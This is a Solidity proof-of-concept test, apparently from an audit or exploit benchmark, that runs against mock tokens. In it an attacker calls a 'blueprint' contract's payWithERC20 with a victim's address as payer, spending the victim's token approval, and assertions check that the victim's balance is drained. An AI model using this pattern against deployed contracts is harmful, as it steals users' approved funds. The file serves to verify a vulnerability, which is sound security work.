// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_277_L05_r1 is ExhibitHarness {
    address internal constant VICTIM = address(0xB0B);
    address internal constant ATTACKER = address(0xBAD);
    uint256 internal constant COST = 100e18;

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);

        mockToken.mint(VICTIM, 1000e18);

        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), COST);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);

        _setup();

        address feeWallet = blueprint.feeCollectionWalletAddress();

        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));

        uint256 victimBefore = mockToken.balanceOf(VICTIM);
        uint256 feeBefore = mockToken.balanceOf(feeWallet);

        vm.prank(ATTACKER);
        blueprint.payWithERC20(address(mockToken), COST, VICTIM, feeWallet);

        assertEq(mockToken.balanceOf(VICTIM), victimBefore - COST, "victim balance not reduced");
        assertEq(mockToken.balanceOf(feeWallet), feeBefore + COST, "fee wallet not credited");
    }
}
